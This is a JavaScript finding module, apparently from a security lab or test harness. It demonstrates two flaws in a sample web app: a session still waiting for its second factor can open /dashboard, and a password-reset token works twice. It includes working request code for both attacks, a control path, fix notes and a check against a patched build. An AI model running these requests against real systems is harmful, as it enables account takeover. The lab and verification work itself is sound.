// Finding: s4-mfa-replay — the second factor is a page, and a reset token is a
// password that never stops working.
const ASSUMED = '2026-12-13T01:00:00.000Z';

module.exports = {
  gate: 'impact',
  meta: {
    id: 's4-mfa-replay',
    station: 's4',
    title: 'A session that still owes its code opens the dashboard, and a reset token works twice',
    endpoint: 'GET /dashboard after POST /login; POST /reset/confirm',
    input: 'the session that exists before the code is entered, and the reset token',
    boundary: 'a session is authenticated only after the second factor, and a reset token is spent by its first use',
    impact: 'a stolen password is enough without the phone, and a reset link read once from a mailbox keeps working after the owner has used it',
    fix: 'keep the session unauthenticated until the code is checked, and clear the token in the same statement that changes the password',
    class: 'Broken authentication',
    cwe: 'CWE-287 Improper Authentication (with CWE-384)',
    owasp: 'A07:2021 Identification and Authentication Failures',
    cvss: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
    residual: 'the reset flow still has no attempt limit and no notice to the owner; the expiry wait is proved in s4-reset-expiry',
    assumption: 'the second factor is only real if the server refuses every route until it is checked, and a token is only single use if the row stops matching',
    assumption_at: ASSUMED,
    steps: [
      '1. Sign in as alice with the password and stop at /mfa. Keep the session cookie.',
      '2. GET /dashboard with that cookie: 200, "Second factor owed: yes".',
      '3. Sign in as alice again, enter the code from /lab/outbox, GET /dashboard: 200.',
      '4. Ask for a reset for bob, read the token, POST /reset/confirm twice with the same token.',
      '5. Both answers are 200: the second one should have been refused.',
      '6. Repeat steps 2 and 4 on the fixed build: /dashboard is 303 to /mfa, and the second confirm is 400.'
    ]
  },

  async control({ api }) {
    // The control is the honest path: password, then the code, then the page.
    const first = await api.request('POST', '/login', {
      body: { email: 'alice@acme.test', password: 'alice123', next: '/dashboard' }
    });
    const raw = first.headers['set-cookie'];
    const cookie = raw ? String(raw[0] || raw).split(';')[0] : null;
    const outbox = await api.request('GET', '/lab/outbox');
    const codes = [...outbox.body.matchAll(/Code: (\d{6})/g)];
    const code = codes.length ? codes[0][1] : null;   // newest first in the page
    await api.request('POST', '/mfa', { body: { code }, cookie });
    return api.request('GET', '/dashboard', { cookie });
  },

  async attack({ api }) {
    // A: the session that still owes its code.
    const pending = await api.request('POST', '/login', {
      body: { email: 'alice@acme.test', password: 'alice123', next: '/dashboard' }
    });
    const raw = pending.headers['set-cookie'];
    const pendingCookie = raw ? String(raw[0] || raw).split(';')[0] : null;
    const dash = await api.request('GET', '/dashboard', { cookie: pendingCookie });

    // B: one reset token, two uses.
    await api.request('POST', '/reset/request', { body: { email: 'bob@globex.test' } });
    const outbox = await api.request('GET', '/lab/outbox');
    const tokens = [...outbox.body.matchAll(/Token: (\d{6})/g)];
    const token = tokens.length ? tokens[0][1] : null;   // newest first in the page
    const first = await api.request('POST', '/reset/confirm', {
      body: { email: 'bob@globex.test', token, new_password: 'bob123' }
    });
    const replay = await api.request('POST', '/reset/confirm', {
      body: { email: 'bob@globex.test', token, new_password: 'bob123' }
    });

    const owed = String(dash.body).includes('Second factor owed: <strong>yes');
    return {
      status: dash.status,
      headers: dash.headers,
      body: dash.body,
      vectors: {
        mfa: { status: dash.status, owed },
        reset: { first: first.status, replay: replay.status, reused: first.status === 200 && replay.status === 200 }
      },
      text: `dashboard ${dash.status} owed=${owed}; reset ${first.status} then ${replay.status}`
    };
  },

  async stillWorks({ api }) {
    const login = await api.request('POST', '/login', {
      body: { email: 'bob@globex.test', password: 'bob123', next: '/dashboard' }
    });
    const raw = login.headers['set-cookie'];
    const cookie = raw ? String(raw[0] || raw).split(';')[0] : null;
    return api.request('GET', '/dashboard', { cookie });
  },

  controlOk(res) {
    return res.status === 200 && String(res.body).includes('Dashboard');
  },

  attackBlocked(res) {
    const v = res.vectors || {};
    return !(v.mfa && v.mfa.owed) && !(v.reset && v.reset.reused);
  }
};
